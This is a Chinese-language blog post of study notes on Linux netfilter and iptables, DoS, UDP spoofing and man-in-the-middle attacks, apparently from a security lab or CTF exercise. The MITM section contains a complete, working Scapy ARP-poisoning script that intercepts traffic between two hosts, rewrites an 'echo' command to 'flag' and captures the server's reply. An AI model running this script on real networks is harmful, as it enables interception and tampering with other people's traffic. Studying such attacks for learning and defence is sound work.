---
layout: post
tags: [linux]
title: "linux Ⅴ：iptables& dos & mitm"
author: wsxk
date: 2026-12-21
comments: true
---

- [1. linux 网络报文数据流图](#1-linux-网络报文数据流图)
  - [1.1 iptables](#11-iptables)
- [2. dos](#2-dos)
- [3. udp spoofing](#3-udp-spoofing)
- [4. man-in-the-middle](#4-man-in-the-middle)



# 1. linux 网络报文数据流图<br>
![](https://raw.githubusercontent.com/wsxk/wsxk_pictures/main/2026-12-15/linux-netfilter.png)
PS: 由chatgpt 6.3 astra生成。<br>
yysy，有了AI后，学习东西相比以前快的多了，主要体现在ai可以很轻松帮你找出全景，这样你就能知道你的操作处于什么阶段，能够达成什么作用。<br>
图中画出了linux netfilter提供的5个hook点。<br>

## 1.1 iptables<br>
`iptables`即管理5个hook点需要做什么的命令工具。<br>
`iptables`可以管理5张linux表，不同的表格可以操纵的hook点也不一样，默认情况下（绝大多数）其实插入的是`filter`表格，详情如下:<br>

| 表 | PREROUTING | INPUT | FORWARD | OUTPUT | POSTROUTING |
|---|---|---|---|---|---|
| **filter** | ❌ | ✅ | ✅ | ✅ | ❌ |
| nat | ✅ | ✅ | ❌ | ✅ | ✅ |
| mangle | ✅ | ✅ | ✅ | ✅ | ✅ |
| raw | ✅ | ❌ | ❌ | ✅ | ❌ |
| security | ❌ | ✅ | ✅ | ✅ | ❌ |

以ipv4报文为例，在总图中走到接收ipv4报文时，流程图还能继续展开，实际的流程如下:<br>
![](https://raw.githubusercontent.com/wsxk/wsxk_pictures/main/2026-12-15/chain.png)

具体操作指令就不说了，可以直接请教各路AI大神。<br>
给个实例:<br>
```
iptables -I INPUT 1 -p tcp --dport 31337 -j DROP
无设置，默认加入filter表中
-I INPUT 1, 插入INPUT链，顺序为1
-p tcp 选择tcp协议
--dport 31337 目的端口为31337
-j DROP 执行丢弃操作
总结，即在收到tcp协议，目的端口为31337的报文时，丢弃。
```

# 2. dos<br>
dos:`denial of service`，通常目的是导致设备服务不可用<br>
通常的思路是开多个线程，每个线程去连接同一个服务，占用服务资源，导致其他用户无法合法使用资源。<br>
缓解措施通常是优先保障已接入用户的服务。<br>
# 3. udp spoofing<br>
核心思想是因为udp没有**状态**这个概念，因此可以任意伪造udp报文去欺骗服务端。<br>

# 4. man-in-the-middle<br>
中间人攻击，非常经典的攻击手法了，核心思想是通过arp欺骗攻击，欺骗客户端和服务端，往攻击者这里发送报文。通常需要使用scapy来写脚本(`scapy的工作层级与tcpdump相同`)，比较复杂，AI的出现解决了这个麻烦。<br>
**解决中间人攻击的方案就是证书认证**<br>
```python
#!/usr/bin/env python3
"""ARP 中间人：把已认证 TCP 连接中的 echo 命令改成 flag，并截获服务器返回的 flag。"""

import threading
import time

from scapy.all import ARP, Ether, IP, Raw, TCP, conf, get_if_hwaddr, getmacbyip, sendp, sniff

IFACE = "eth0"
CLIENT_IP = "10.0.0.2"
SERVER_IP = "10.0.0.3"
SERVER_PORT = 31337
POISON_INTERVAL = 0.5

conf.verb = 0


def change_ip_forward(value):
    with open("/proc/sys/net/ipv4/ip_forward", "w", encoding="ascii") as file:
        file.write(f"{value}\n")


def read_ip_forward():
    with open("/proc/sys/net/ipv4/ip_forward", "r", encoding="ascii") as file:
        return file.read().strip()


def main():
    attacker_mac = get_if_hwaddr(IFACE)
    client_mac = getmacbyip(CLIENT_IP)
    server_mac = getmacbyip(SERVER_IP)
    if not client_mac or not server_mac:
        raise SystemExit("无法解析客户端/服务器的 MAC 地址。")

    client_mac = client_mac.lower()
    server_mac = server_mac.lower()

    old_forward = read_ip_forward()
    try:
        change_ip_forward(0)
    except OSError as exc:
        if old_forward != "0":
            raise SystemExit(f"请先执行 sysctl -w net.ipv4.ip_forward=0（{exc}）")

    # 告诉客户端：10.0.0.3 的 MAC 是攻击者；告诉服务器：10.0.0.2 的 MAC 是攻击者
    poison_to_client = Ether(dst=client_mac, src=attacker_mac) / ARP(
        op=2,
        psrc=SERVER_IP,
        hwsrc=attacker_mac,
        pdst=CLIENT_IP,
        hwdst=client_mac,
    )
    poison_to_server = Ether(dst=server_mac, src=attacker_mac) / ARP(
        op=2,
        psrc=CLIENT_IP,
        hwsrc=attacker_mac,
        pdst=SERVER_IP,
        hwdst=server_mac,
    )

    stop_poison = threading.Event()
    done = threading.Event()
    flag_requested = False
    forwarded = 0

    def poison_loop():
        while not stop_poison.is_set():
            try:
                sendp([poison_to_client, poison_to_server], iface=IFACE, verbose=False)
            except OSError:
                pass
            stop_poison.wait(POISON_INTERVAL)

    def handle_packet(packet):
        nonlocal flag_requested, forwarded

        if not packet.haslayer(Ether) or not packet.haslayer(IP) or not packet.haslayer(TCP):
            return
        if packet[Ether].dst.lower() != attacker_mac.lower():
            return
        if packet[Ether].src.lower() not in (client_mac, server_mac):
            return

        ip = packet[IP]
        tcp = packet[TCP]
        if not (
            (ip.src == CLIENT_IP and ip.dst == SERVER_IP)
            or (ip.src == SERVER_IP and ip.dst == CLIENT_IP)
        ):
            return

        payload = bytes(tcp.payload)
        client_to_server = ip.src == CLIENT_IP
        captured_flag = None

        if (
            client_to_server
            and tcp.dport == SERVER_PORT
            and payload == b"echo"
        ):
            # echo 和 flag 都是 4 字节；只改载荷，TCP 序号/长度保持不变
            if packet.haslayer(Raw):
                packet[Raw].load = b"flag"
            else:
                tcp.add_payload(Raw(b"flag"))
            flag_requested = True
            print("[*] 拦截到 echo，已改写为 flag")

        elif (
            not client_to_server
            and tcp.sport == SERVER_PORT
            and payload
            and flag_requested
            and payload not in (b"secret: ", b"command: ")
        ):
            captured_flag = payload

        # veth 的校验和卸载会让抓到的包的校验和不可靠；转发的包统一重算
        del packet[IP].chksum
        del packet[TCP].chksum

        # 手工完成二层转发：内核 ip_forward 已关闭，避免重复转发
        packet[Ether].src = attacker_mac
        packet[Ether].dst = server_mac if client_to_server else client_mac
        sendp(packet, iface=IFACE, verbose=False)
        forwarded += 1
        if forwarded == 1:
            print("[*] 已开始转发客户端与服务器之间的流量")

        if captured_flag is not None:
            print(f"[+] 截获 flag: {captured_flag.decode(errors='replace').strip()}")
            done.set()

    poison_thread = threading.Thread(target=poison_loop, daemon=True)
    try:
        poison_thread.start()
        time.sleep(0.2)
        print("[*] ARP 毒化已启动，等待客户端发送 echo ……")
        sniff(
            iface=IFACE,
            prn=handle_packet,
            store=False,
            stop_filter=lambda _: done.is_set(),
        )
    except KeyboardInterrupt:
        print("\n[*] 已停止。")
    finally:
        stop_poison.set()
        poison_thread.join(timeout=2)

        # 用真实 MAC 多次发送 ARP 修复报文
        restore_to_client = Ether(dst=client_mac, src=attacker_mac) / ARP(
            op=2,
            psrc=SERVER_IP,
            hwsrc=server_mac,
            pdst=CLIENT_IP,
            hwdst=client_mac,
        )
        restore_to_server = Ether(dst=server_mac, src=attacker_mac) / ARP(
            op=2,
            psrc=CLIENT_IP,
            hwsrc=client_mac,
            pdst=SERVER_IP,
            hwdst=server_mac,
        )
        for _ in range(5):
            sendp([restore_to_client, restore_to_server], iface=IFACE, verbose=False)
            time.sleep(0.1)

        try:
            change_ip_forward(old_forward)
        except OSError:
            pass
        print("[*] ARP 表已恢复。")


if __name__ == "__main__":
    main()
```

<!-- Google tag (gtag.js) -->
<script async src="https://www.googletagmanager.com/gtag/js?id=G-C22S5YSYL7"></script>
<script>
  window.dataLayer = window.dataLayer || [];
  function gtag(){dataLayer.push(arguments);}
  gtag('js', new Date());

  gtag('config', 'G-C22S5YSYL7');
</script>